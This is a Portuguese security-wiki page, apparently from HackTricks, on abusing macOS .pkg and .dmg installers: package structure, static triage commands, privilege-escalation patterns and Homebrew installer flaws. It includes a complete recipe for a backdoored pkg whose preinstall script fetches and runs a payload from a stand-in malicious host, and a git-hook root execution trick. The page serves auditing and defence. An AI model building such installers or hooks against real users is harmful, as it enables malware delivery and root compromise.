# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Abuso de instaladores do macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Informações básicas sobre pacotes

Um **pacote instalador** do macOS (também conhecido como arquivo `.pkg`) é um formato de arquivo usado pelo macOS para **distribuir software**. Esses arquivos são como uma **caixa que contém tudo de que um software** precisa para ser instalado e funcionar corretamente.

O próprio arquivo do pacote é um arquivo compactado que contém uma **hierarquia de arquivos e diretórios que será instalada no** computador de destino. Ele também pode incluir **scripts** para executar tarefas antes e depois da instalação, como configurar arquivos de configuração ou remover versões antigas do software.

### <span class="translation-source-anchor" id="package-structure"></span>Estrutura do pacote

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**: personalizações (título, texto de boas-vindas…) e verificações de scripts/instalação
- **PackageInfo (xml)**: informações, requisitos de instalação, local de instalação, caminhos para scripts a executar
- **Bill of materials (bom)**: lista de arquivos a instalar, atualizar ou remover, com permissões de arquivo
- **Payload (arquivo CPIO compactado com gzip)**: arquivos a instalar no `install-location` especificado em PackageInfo
- **Scripts (arquivo CPIO compactado com gzip)**: scripts de pré e pós-instalação e outros recursos extraídos para um diretório temporário para execução.

### <span class="translation-source-anchor" id="decompress"></span>Descompactar

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Para visualizar o conteúdo do instalador sem descompactá-lo manualmente, você também pode usar a ferramenta gratuita [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/).

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Atalhos para triagem estática

Se o objetivo for a análise, tente **evitar abrir o pacote primeiro com `Installer.app`**. Alguns pacotes podem executar código assim que o Instalador é aberto (por exemplo, por meio de `system.run()` ou de plug-ins do instalador); por isso, a extração offline costuma ser o ponto de partida mais seguro.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Informações básicas sobre DMG

Arquivos DMG, ou imagens de disco da Apple, são um formato de arquivo usado pelo macOS da Apple para imagens de disco. Um arquivo DMG é essencialmente uma **imagem de disco que pode ser montada** (contém seu próprio sistema de arquivos) com dados brutos em blocos, geralmente compactados e, às vezes, criptografados. Quando você abre um arquivo DMG, o macOS **o monta como se fosse um disco físico**, permitindo acessar seu conteúdo.

> [!CAUTION]
> Observe que os instaladores **`.dmg`** são compatíveis com **tantos formatos** que, no passado, alguns deles que continham vulnerabilidades foram explorados para obter **execução de código no kernel**.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Estrutura da imagem de disco

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

A hierarquia de um arquivo DMG pode variar de acordo com o conteúdo. No entanto, no caso de DMGs de aplicativos, ela geralmente segue esta estrutura:

- Nível superior: é a raiz da imagem de disco. Geralmente contém o aplicativo e, possivelmente, um link para a pasta Aplicativos.
  - Aplicativo (.app): é o aplicativo propriamente dito. No macOS, um aplicativo normalmente é um pacote que contém vários arquivos e pastas individuais que compõem o aplicativo.
  - Link para Aplicativos: é um atalho para a pasta Aplicativos no macOS. O objetivo é facilitar a instalação do aplicativo. Você pode arrastar o arquivo .app até esse atalho para instalar o app.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Escalação de privilégios por abuso de pacotes

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Execução em diretórios públicos

Se um script de pré ou pós-instalação executar um arquivo como **`/var/tmp/Installerutil`** e um invasor puder substituir esse arquivo, poderá escalar privilégios quando o instalador o invocar. As palestras e demonstrações citadas mostram variantes desse padrão inseguro de script externo.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Esta é uma [função pública](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg) que vários instaladores e atualizadores chamarão para **executar algo como root**. Esta função aceita como parâmetro o **caminho** do **arquivo** a **executar** ; no entanto, se um invasor puder **modificar** esse arquivo, poderá **abusar** da execução como root para **escalar privilégios**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Para mais informações, confira esta palestra: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Abuso do ambiente e do shebang

Vulnerabilidades modernas do PackageKit mostraram que scripts de instalação costumam ser executados como **código confiável de root** , embora mantenham por perto um contexto controlado pelo invasor. Ao auditar pacotes de fornecedores, preste atenção especial a:

- Interpretadores de shell, como `#!/bin/zsh` / `#!/bin/bash`
- Chamadas como `sudo -u $USER`, `launchctl asuser` ou qualquer lógica que confie em `$USER`, `$HOME`, `PATH`, `TMPDIR` ou caminhos relativos
- Interpretadores que não são de shell e podem carregar arquivos de inicialização ou bibliotecas controlados pelo usuário

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Para o bug de ambiente root do PackageKit de 2024 (herança de `~/.zshenv` / `~/.bash*` durante instalações iniciadas pelo usuário), consulte [a página genérica sobre escalação de privilégios no macOS](../macos-privilege-escalation.md). Se o pacote tiver **assinatura da Apple**, o mesmo bug de script pode se tornar **relevante para SIP/TCC** , pois `system_installd` pode ter `com.apple.rootless.install.heritable`; consulte [a página sobre SIP](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Entradas com estado e callbacks implícitos

Não restrinja a análise à injeção de comandos óbvia. Um `preinstall`/`postinstall` executado como root pode atravessar uma fronteira de confiança sempre que consumir **estado que já existia antes da instalação**: arquivos previsíveis em `/tmp` ou `/var/tmp`, uma árvore de instalação existente gravável pelo usuário, arquivos de configuração, metadados de repositório ou um nome de usuário posteriormente passado a `chown`.<sup>[[9]](#references)[[10]](#references)</sup>

Duas falhas recentes do instalador do Homebrew ilustram variantes reutilizáveis:

- **Propriedade escolhida pelo invasor:** uma substituição de usuário do pacote foi lida do caminho previsível `/var/tmp/.homebrew_pkg_user.plist` sem validar o proprietário, as permissões, as ACLs, o estado do link simbólico ou a procedência. Um usuário com poucos privilégios poderia selecionar a própria conta, e um `postinstall` posterior executado como root transferiria recursivamente para essa conta a propriedade da árvore e do cache do Homebrew. Essa era uma falha de atribuição de privilégios, não de injeção de shell.<sup>[[9]](#references)</sup>
- **Callbacks de ferramentas de uma árvore existente:** um `postinstall` executado como root executou `git checkout` dentro de uma instalação que podia ser gravada intencionalmente pelo usuário normal. Assim, instalar um executável em `.git/hooks/post-checkout` transformou uma atualização posterior do pacote via GUI/MDM em execução de código como root. No caminho Intel, mesclar o diretório `.git` do pacote ao repositório existente também preservou hooks adicionados pelo atacante.<sup>[[10]](#references)</sup>

A segunda primitiva é fácil de reproduzir durante um teste autorizado; o gatilho só ocorre quando o instalador privilegiado vulnerável executa posteriormente uma operação do Git capaz de acionar hooks.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Expanda os pacotes aninhados e mapeie cada origem controlada pelo atacante até um destino privilegiado. Além da execução direta, procure parsers, alterações de propriedade e ferramentas com mecanismos de plug-ins/hooks.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Para reforçar a segurança, mova as entradas privilegiadas para um diretório de preparação pertencente ao root e valide cada caminho imediatamente antes de usá-lo (arquivo regular, proprietário/modo esperados, sem ACL insegura e sem seguir links simbólicos). Evite alterar recursivamente a propriedade a partir de uma identidade não confiável. Quando for necessário executar o Git sobre uma árvore preexistente, suprima explicitamente os callbacks (por exemplo, `git -c core.hooksPath=/dev/null ...`) ou substitua atomicamente os metadados do repositório antes de invocar o Git.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Execução por montagem

Se um instalador grava em `/tmp/fixedname/bla/bla`, é possível **criar uma montagem** sobre `/tmp/fixedname` com noowners para que você possa **modificar qualquer arquivo durante a instalação** e abusar do processo de instalação.

Um exemplo disso é o **CVE-2021-26089** , que conseguiu **sobrescrever um script periódico** para obter execução como root. Para mais informações, confira a palestra: [**OBTS v4.0: "Mount(ain) of Bugs" - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>pkg como malware

### <span class="translation-source-anchor" id="empty-payload"></span>Payload vazio

É possível simplesmente gerar um arquivo **`.pkg`** com **scripts de pré e pós-instalação** sem nenhum payload real, além do malware dentro dos scripts.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JS no XML de Distribution

É possível adicionar tags **`<script>`** ao arquivo **distribution xml** do pacote; esse código será executado e poderá **executar comandos** usando **`system.run`**:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

Nos pacotes de distribuição, isso geralmente depende de o arquivo `Distribution` de nível superior habilitar scripts externos, por exemplo, com `allow-external-scripts="true"`. Portanto, revisar apenas `preinstall` / `postinstall` não é suficiente: o próprio **XML de Distribution** pode conter hooks `installation-check` / `volume-check` e caminhos de execução direta com `system.run()` / `system.runOnce()`.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Instalador com backdoor

Instalador malicioso que usa um script e código JS dentro de dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [DEF CON 27 - Descompactando pacotes: uma análise interna dos pacotes do instalador do macOS e falhas de segurança comuns](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: "O mundo selvagem dos instaladores do macOS" - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - Descompactando pacotes: uma análise interna dos pacotes do instalador do macOS](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – Red Teaming no macOS: explorando pacotes de instalação](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: escalonamento de privilégios no PackageKit do macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Quebrando o SIP com pacotes assinados pela Apple](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: "Montanha de bugs" - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - Morte por mil instaladores no macOS, e está tudo quebrado!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [O instalador do Homebrew para macOS confia em um plist package-user controlado pelo usuário](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Execução de código como root por meio de hooks do Git em um postinstall de PKG do macOS](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
